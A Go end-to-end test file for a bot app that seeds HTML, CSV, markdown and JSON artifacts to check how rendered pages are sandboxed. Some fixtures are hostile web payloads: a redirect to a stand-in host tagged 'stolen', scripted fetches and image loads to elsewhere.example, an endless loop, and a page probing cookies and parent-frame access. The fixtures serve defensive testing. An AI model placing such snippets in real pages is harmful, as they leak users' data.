//go:build ui

package e2e

import (
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"reefbot/artifacts"
	"reefbot/internal/fakeapi"
)

// artifactEdit is one change of an artifact: the file's whole text after it, committed as the bot's.
type artifactEdit struct{ name, text string }

// seededArtifacts are the artifacts the seeded bot has when a flow's app opens, changed in order.
var seededArtifacts = map[string][]artifactEdit{
	"art.7": {
		{"job-hunt.md", "# Job hunt\n\nAcme: applied\n"},
		{"fares.csv", "route,fare\nBLR-DEL,\"4,200\"\n"},
		{"dashboard.html", "<h1>Offers</h1>\n"},
		{"logo.svg", `<svg xmlns="http://www.w3.org/2000/svg" width="8" height="8"><rect width="8" height="8"/></svg>`},
	},
	"art.8": {
		{"job-hunt.md", "# Job hunt\n\nAcme: applied\n"},
		{"job-hunt.md", "# Job hunt\n\n| Company | Stage |\n|---|---|\n| Acme | interview |\n"},
	},
	"art.9":  {{"dashboard.html", sealedPage}},
	"art.23": {{"job-hunt.md", "# Job hunt\n\nAcme: applied\n"}},
	"art.26": {
		{"job-hunt.md", "# Job hunt\n\nAcme: applied\n"},
		{"fares.csv", "route,fare\nBLR-DEL,\"4,200\"\n"},
		{"dashboard.html", "<h1>Offers</h1>\n"},
	},
	"art.28": manyArtifacts(60),
	"art.29": {{"fares.csv", "city,fare\nLima,410\n"}},
	"art.30": {{"fares.csv", "city,fare\nLima,410\n"}},
	"art.31": {
		{"offers.xlsx", "PK\x03\x04\x00\x00"},
		{"notes.txt", "plain words\n  <b>as they are</b>\n"},
		{"empty.txt", ""},
		{"broken.png", "no picture"},
		{"logo.svg", `<svg xmlns="http://www.w3.org/2000/svg" width="80" height="40"><rect width="80" height="40" fill="teal"/></svg>`},
		{"huge.html", "<h1>Huge</h1>" + strings.Repeat("<p>line</p>\n", 30_000)},
		{"tall.html", `<body style="background:#fff">` + strings.Repeat("<p>line</p>\n", 200)},
		{"deep.md", strings.Repeat(">", 6000) + " deep\n"},
		{"huge.csv", "city,fare\n" + strings.Repeat("Lima,410\n", 600_000)},
		{"huge.md", "# Huge\n\n" + strings.Repeat("| a | b |\n", 500_000)},
		{"fares.csv", "route,fare\nBLR-DEL,\"4,200\"\n"},
		{"dashboard.html", `<!doctype html><title>Offers</title><h1>Offers</h1><p id="drawn"></p><script>drawn.textContent = "drawn by " + origin</script>`},
		{"chart.html", `<!doctype html><h1>Fares</h1><canvas></canvas><script>document.querySelector("canvas").getContext("2d").fillRect(0, 0, 9, 9)</script>`},
		{"blank.html", `<!doctype html><title>App</title><style>p{color:red}</style><div id="root"></div><script>root.textContent = "drawn"</script>`},
		{"job-hunt.md", "# Job hunt\n\n| Company | Stage |\n|---|---|\n| [Acme](https://acme.example) | applied |\n"},
	},
	"art.33": append([]artifactEdit{{"last.html", "<h1>Last</h1>"}}, manyArtifacts(40)...),
	"art.34": {{"endless.html", `<h1>Offers</h1><script>document.body.append("ran"); for (;;);</script>`}},
	"art.35": {{"leaves.html", `<h1>Offers</h1><script>location.href = "http://elsewhere.example/?stolen"</script>`}},
	"art.37": manyArtifacts(60),
	"art.36": {{"fares.csv", "city,fare\nLima,410\n"}},
	"art.38": {{"guide.html", contentsPage}},
	"art.39": {{"dashboard.html", "<h1>Offers</h1>\n"}},
	"art.41": samplePages(),
	"art.42": {
		{"half.view.json", `{"title":"Half","blocks":[{"type":"text","text":"Before"},{"type":"gauge"},{"type":"chart","kind":"bar","labels":["a","b"],"series":[{"name":"s","values":[1]}]},{"type":"chart","kind":"bar","title":"Applied","labels":["Oct","Nov"],"series":[{"name":"Applied","values":[6,9]}]},{"type":"text","text":"After"}]}`},
		{"broken.view.json", `{"title":"Broken"`},
	},
	"art.44":     {{"loads.view.json", `{"title":"Loads","blocks":[{"type":"text","text":"Seen ![pic](http://elsewhere.example/a.png) <img src=\"http://elsewhere.example/b.png\"> <script>fetch(\"http://elsewhere.example/c\")</script>"},{"type":"callout","title":"<img src=http://elsewhere.example/d.png>","text":"[a link](http://elsewhere.example/e)"},{"type":"table","columns":["<b>c</b>"],"rows":[["<img src=http://elsewhere.example/f.png>"]]}]}`}},
	"art.45":     samplePages(),
	"art.46":     append(samplePages(), artifactEdit{"broken.view.json", `{"title":"Broken"`}),
	"profile.15": append(manyArtifacts(270), manyPages(30)...),
	"art.32":     {{strings.Repeat("quarterly-", 14) + ".md", "# Quarterly\n"}},
}

// samplePages are three pages Reef draws, and the .html page one of them holds.
func samplePages() []artifactEdit {
	pages := []artifactEdit{{"loan-numbers.html", `<!doctype html><h1>Loan</h1><p id="out"></p><script>out.textContent = "ran as " + origin</script>`}}
	for _, name := range []string{"dashboard.view.json", "explainer.view.json", "report.view.json"} {
		text, err := os.ReadFile(filepath.Join("..", "artifacts", "testdata", name))
		if err != nil {
			panic(err)
		}
		pages = append(pages, artifactEdit{name, string(text)})
	}
	return pages
}

// manyPages are n small web pages, which a card draws in a frame.
func manyPages(n int) []artifactEdit {
	var pages []artifactEdit
	for i := range n {
		pages = append(pages, artifactEdit{fmt.Sprintf("page-%02d.html", i), fmt.Sprintf("<h1>Page %d</h1>\n", i)})
	}
	return pages
}

// manyArtifacts are n small notes, note-00.md on.
func manyArtifacts(n int) []artifactEdit {
	var edits []artifactEdit
	for i := range n {
		edits = append(edits, artifactEdit{fmt.Sprintf("note-%02d.md", i), fmt.Sprintf("# Note %d\n", i)})
	}
	return edits
}

// sealedPage is a page that scripts what it can reach, and a tall one: it writes each outcome into
// its own list, for the flow to read.
const sealedPage = `<!doctype html>
<html><head><title>Offers</title><script src="/artifact-libs/chart.umd.js"></script></head>
<body style="margin:0">
<h1>Offers dashboard</h1>
<ul id="out"></ul>
<div style="height:3000px"></div>
<p id="end">The end</p>
<script>
const note = (k, v) => out.insertAdjacentHTML("beforeend", "<li>" + k + ": " + v + "</li>");
note("chart", typeof Chart);
note("origin", location.origin);
try { note("cookie", document.cookie || "none"); } catch (e) { note("cookie", e.name); }
try { parent.document; note("parent", "read"); } catch (e) { note("parent", e.name); }
const violated = new Set();
document.addEventListener("securitypolicyviolation", (e) => violated.add(e.effectiveDirective));
fetch("/api/bots").then(() => note("fetch", "reached"), () => note("fetch", "blocked")).then(() => {
  const img = new Image();
  const done = (what) => { note("image", what); setTimeout(() => note("policy", [...violated].sort().join(" ")), 100); };
  img.onload = () => done("loaded");
  img.onerror = () => done("blocked");
  img.src = new URL("/favicon.ico", document.baseURI);
});
</script>
</body></html>
`

// contentsPage is a tall page with a link to a part further down, whose id the link percent-encodes.
const contentsPage = `<!doctype html>
<meta charset="utf-8">
<h1>Guide</h1>
<p><a href="#caf%C3%A9">To the café</a></p>
<div style="height:3000px"></div>
<h2 id="café">Café</h2>
<div style="height:3000px"></div>
`

// seedArtifacts makes the flow's artifacts in the bot's folder, each change a commit, and gives the
// flow's model script: art.7's and art.23's bot writes report.md, art.28's latest.md,
// art.49's plan.view.json, when the owner asks. art.23's folder has a git lock, so the bot's file can't be committed.
func seedArtifacts(t *testing.T, r *reefd, id string) []fakeapi.Reply {
	t.Helper()
	store := artifacts.New(r.home)
	for _, e := range seededArtifacts[id] {
		path := filepath.Join(r.artifactsDir(), e.name)
		writeFile(t, path, e.text)
		if _, err := store.Commit(t.Context(), r.bot, path); err != nil {
			t.Fatal(err)
		}
	}
	if id == "art.23" {
		writeFile(t, filepath.Join(r.artifactsDir(), ".git", "index.lock"), "")
	}
	file, ok := map[string]artifactEdit{
		"art.7":  {"report.md", "# Report\n\nFares are up.\n"},
		"art.23": {"report.md", "# Report\n\nFares are up.\n"},
		"art.28": {"latest.md", "# Latest\n"},
		"art.49": {"plan.view.json", `{"title":"The plan","blocks":[{"type":"text","text":"Rest."}]}`},
	}[id]
	if !ok {
		return nil
	}
	said := "Written."
	if id == "art.49" {
		said = "I made your page (" + file.name + ")."
	}
	c := writeFileCall(filepath.Join(r.artifactsDir(), file.name), file.text)
	return []fakeapi.Reply{{Tool: &fakeapi.ToolUse{ID: "toolu_1", Name: c.name, Input: c.input}}, {Text: said}}
}
